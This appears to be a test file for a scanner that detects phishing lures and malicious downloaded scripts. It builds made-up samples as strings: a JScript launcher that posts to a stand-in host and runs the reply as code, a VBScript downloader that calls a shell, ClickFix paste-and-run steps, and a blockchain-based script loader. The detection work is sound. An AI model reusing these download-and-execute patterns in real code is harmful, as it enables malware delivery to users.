{ const cls = 'JUqwCArkvu'; const brk = (w) => w.replace(/^([A-Za-z]{3})([A-Za-z])/, '$1<a class="' + cls + '"></a>$2'); const words = 'Food and Drink Information Explore a variety of delicious food options including appetizers main courses and desserts Bruschetta Stuffed Mushrooms Garlic Bread'.split(' ');
  const html = '<!doctype html><html><head><title>Confirm your identity</title><style>.profile{display:none}</style></head><body><form><div class="cf-turnstile"></div><button type="submit" style="display: none;"></button></form><div class="profile"><header><h1>' + words.slice(0, 4).map(brk).join(' ') + '</h1></header><p>' + words.slice(4).map(brk).join(' ') + '</p></div></body></html>';
  const want = words.filter((w) => /^[A-Za-z]{4}/.test(w)).length; const a = L.scanMarkupForBrokenWords(html);
  assert.ok(a && a.kind === 'empty elements' && a.count === want && a.element === 'a' && a.class_name === cls, JSON.stringify(a) + ' want ' + want);
  assert.ok(/^Food and Drink Information Explore a variety of delicious food options/.test(a.reads_as) && /^Foo d and Dri nk Inf ormation/.test(a.in_markup), JSON.stringify([a.reads_as, a.in_markup]));
  const hide = (w, j) => w.replace(/^([A-Za-z]{2})([A-Za-z])/, '$1<span style="' + (j % 2 ? 'display:none' : 'font-size: 0px') + '">xq</span>$2'); const text2 = 'Verify your account before the meeting starts because access expires tonight'.split(' ');
  const b = L.scanMarkupForBrokenWords('<html><body><div class="box"><h2>' + text2.map(hide).join(' ') + '</h2><p>Nothing else is on this page of the test, only this one line and its button.</p></div></body></html>');
  assert.ok(b && b.kind === 'hidden pieces of text' && b.count === text2.length && /^Verify your account before the meeting starts/.test(b.reads_as) && /^Vexqrify yoxqur acxqcount/.test(b.in_markup), JSON.stringify(b));
  const plain = '<html><body><h1>Contents</h1>' + Array.from({ length: 30 }, (_, i) => '<p><a id="s' + i + '"></a> Section ' + i + ' <i class="icon icon-arrow"></i> begins here and <span></span> goes on with ordinary words.</p>').join('') + '</body></html>';
  assert.equal(L.scanMarkupForBrokenWords(plain), null, 'empty anchors and icons between words are not words broken up');
  assert.equal(L.scanMarkupForBrokenWords('<html><body><p>' + words.slice(0, 6).map(brk).join(' ') + ' and then a long tail of ordinary text that says nothing in particular at all, for the length of the page.</p></body></html>'), null, 'a few are not told'); }
console.log('lure-patterns words broken up in markup ok');
// A kept download that is a script is read for what it does. A fake browser-update
// page handed over a 322-byte .js file; the case named the file and its hash and nothing more. Its text makes a request object, sends
// a POST with a fixed body to another host, and passes the reply to a function that runs text as code: the host it names was nowhere
// in the case. The text below is made up in that shape and put together from pieces; nothing is run.
{ const J = (...p) => p.join('');
  const launcher = ['try {', J("var a = new this['Active", "XObject']('MSXML2.XML", "HTTP');"), "var b = 'https://stage.lure-site.example/Xgd37BKqtSdK7BK31NWVECWD=';", "a['open']('POST', b, false);", "a['send']('qFqoNKpUlzqVrbsuXDw1NsJK6VnOEXMMTALI8YvaRQ==');", "e(a['responseText']);", '}', 'catch(e){}', '', 'function e(f) {', J('(new Func', 'tion(f)());'), '}'].join('\r\n');
  const a = require('../lib/script-readers').scanScriptFileForActions(launcher, 'Google_Launcher.js'); assert.ok(a && a.language === 'JScript' && a.signals.length >= 3, JSON.stringify(a));
  assert.deepStrictEqual(a.actions.fetches, [{ url: 'https://stage.lure-site.example/Xgd37BKqtSdK7BK31NWVECWD=', method: 'POST', body_length: 44, run_as_code: true, code_call: 'new Function' }], JSON.stringify(a.actions)); assert.deepStrictEqual(a.actions.runs, []);
  const vbs = [J('Set sh = Create', 'Object("WScript.Sh', 'ell")'), J('Set h = Create', 'Object("WinHttp.WinHttp', 'Request.5.1")'), 'h.Open "GET", "http://203.0.113.9/next.txt", False', 'h.Send', J('sh.R', 'un "cmd /c echo made-up", 0, False'), ''].join('\r\n');
  const b = require('../lib/script-readers').scanScriptFileForActions(vbs, 'invoice.vbs'); assert.ok(b && b.language === 'VBScript' && b.actions.fetches.length === 1 && b.actions.fetches[0].url === 'http://203.0.113.9/next.txt' && b.actions.fetches[0].method === 'GET' && !b.actions.fetches[0].run_as_code && b.actions.runs.length === 1 && b.actions.runs[0].target === 'cmd /c echo made-up', JSON.stringify(b));
  const lib = '/*! a made-up library */\n(function (w) { function ajax(u, cb) { var x = new XMLHttpRequest(); x.open("GET", u); x.onload = function () { cb(JSON.parse(x.responseText)); }; x.send(); } w.lib = { ajax: ajax }; })(window);\n' + '// padding\n'.repeat(10);
  assert.equal(require('../lib/script-readers').scanScriptFileForActions(lib, 'lib.min.js'), null, 'an ordinary script for a page is not a Windows script');
  assert.equal(require('../lib/script-readers').scanScriptFileForActions('{"name":"settings","items":[1,2,3],"note":"a file of data, not a script at all"}', 'data.js'), null); }
console.log('lure-patterns a kept script download read for what it does ok');
// Paste-and-run steps drawn with each key in its own box. The lure's dialog read, on
// screen, "1 Press [Windows key] + X  2 Press I  3 Press Ctrl + V  4 Press Enter"; the displayed text of such a dialog has every key on
// a line of its own, the pattern looked for the keys of a step on one line, and the case said the steps were "in the markup, not on
// screen" while they were on screen. The instruction patterns are also tried on the text with its line breaks read as spaces; how
// far apart the words may be stays the same.
{ const shown = ['Human Verification', 'Complete the steps below', '\u2328 Perform the steps on your keyboard', '1', 'Press ', '?', 'This is the Windows key, located at the bottom of your keyboard between Ctrl and Alt', '+', 'X', '2', 'Press ', 'I', '3', 'Press ', 'Ctrl', '+', 'V', '4', 'Press ', 'Enter \u21b5', '9807f30cefb52fa9'].join('\n');
  const a = L.scanLureText(shown).find((x) => x.family === 'clickfix-instructions'); assert.ok(a && /Press Ctrl \+ V 4 Press Enter/.test(a.text) && !/\n/.test(a.text), 'steps with each key on its own line are read: ' + JSON.stringify(L.scanLureText(shown)));
  const apart = ['To paste text use', 'Ctrl', '+', 'V', 'in any editor. ' + 'This paragraph goes on for a while about other things entirely. '.repeat(2), 'When you are done press', 'Enter'].join('\n');
  assert.ok(!L.scanLureText(apart).some((x) => x.family === 'clickfix-instructions'), 'words that are far apart are still not steps: ' + JSON.stringify(L.scanLureText(apart))); }
console.log('lure-patterns steps drawn with each key in its own box ok');
// Page code that looks a host up on a blockchain and can add a script to the page. A fake installer page held an inline
// script that, on the first click of a button, asked an Ethereum name record for a host and loaded a script from it; nothing was
// clicked, nothing ran, and the case read clear. Read at capture from the text only. Made-up names and hosts throughout.
{ const R = require('../lib/script-readers'); const call = 'eth' + '_call'; const mk = 'document.createElement(\'script\')';
  const loader = '(() => { const rpc = "https://rpc.chain.example/v1"; async function ask(to, data) { const r = await fetch(rpc, { method: "POST", body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "' + call + '", params: [{ to, data }, "latest"] }) }); return (await r.json()).result; }\n' +
    'async function load() { const host = await ask("0x00000000000000000000000000000000000c0ffe", "0x59d1d43c"); const s = ' + mk + '; s.src = "https://" + host + "/next.js"; document.head.appendChild(s); }\nwindow.Loader = { load }; })();';
  const page = '<!doctype html><html><head><title>Installer</title><script data-manual="true" data-ens="demo-lookup.eth" data-rpc="https://rpc.chain.example/v1" data-record="next-domain">' + loader + '</script></head><body><a href="#go">Install</a></body></html>';
  const f = R.scanCodeForChainLookup(page, 'text/html'); assert.equal(f.length, 1, JSON.stringify(f));
  assert.ok(f[0].rpc_hosts.includes('rpc.chain.example') && f[0].names.includes('demo-lookup.eth') && f[0].contracts.includes('0x00000000000000000000000000000000000c0ffe') && f[0].attributes['data-record'] === 'next-domain' && f[0].where === 'inline script 1', JSON.stringify(f[0]));
  assert.equal(R.scanCodeForChainLookup(loader, 'text/javascript').length, 1, 'the same code served as a script file');
  const balance = '<html><body><script>fetch("https://rpc.chain.example", { method: "POST", body: JSON.stringify({ method: "' + call + '", params: [] }) });</script><script>var s = ' + mk + '; s.src = "/app.js"; document.body.appendChild(s);</script></body></html>';
  assert.equal(R.scanCodeForChainLookup(balance, 'text/html').length, 0, 'a contract call and a script element in two different scripts are not one lookup');
  assert.equal(R.scanCodeForChainLookup('<html><body><script>var s = ' + mk + '; s.src = "/a.js";</script></body></html>', 'text/html').length, 0, 'a script element alone');
  assert.equal(R.scanCodeForChainLookup('<html><body><script>fetch("/rpc", { body: "' + call + '" });</script></body></html>', 'text/html').length, 0, 'a contract call alone');
  assert.equal(R.scanCodeForChainLookup(loader + '\n' + '/* bundle filler */ var x = 1;\n'.repeat(9000), 'text/javascript').length, 0, 'a large bundle (a wallet library with a loader) is not read');
}
console.log('script-readers page code that looks a host up on a blockchain ok');
// DataDome’s CAPTCHA frame (geo.captcha-delivery.com, seen on yelp.com) and HUMAN’s (captcha.px-cloud.net) are CAPTCHA
// providers’ own frames: their wording is the genuine check, not a lure. On yelp.com the case read "CAPTCHA wording in a frame from
// geo.captcha-delivery.com ... That host is not a CAPTCHA provider."
{ for (const h of ["geo.captcha-delivery.com", "ct.captcha-delivery.com", "captcha.px-cloud.net"]) assert.deepEqual(L.scanLureText("Verify you are human. I am not a robot", h), [], h + ': a CAPTCHA provider’s frame is left out');
  assert.ok(L.scanLureText("Verify you are human. I am not a robot", "captcha-delivery.com.evil.test").length > 0, "a look-alike host is not a provider"); }
console.log("lure-patterns DataDome and HUMAN check frames are providers ok");
// French typography puts a space before a colon. Cloudflare's French challenge page reads "Ray ID : a68e09666db923c3"
// (seen on laredoute.fr); it is Cloudflare's wording as much as "Ray ID: ...".
{ assert.ok(L.scanLureText('Un c\u0153ur bat en vous. Merci de confirmer que vous n\u2019\u00eates pas un robot. Ray ID : a68e09666db923c3 Client', 'www.shop.example').some((h) => h.family === 'fake-cloudflare'), 'Ray ID with a space before the colon');
  assert.ok(!L.scanLureText('Order ID : a68e09666db923c3', 'www.shop.example').some((h) => h.family === 'fake-cloudflare'), 'another ID is not Cloudflare wording'); }
console.log('lure-patterns Cloudflare Ray ID in French typography ok');
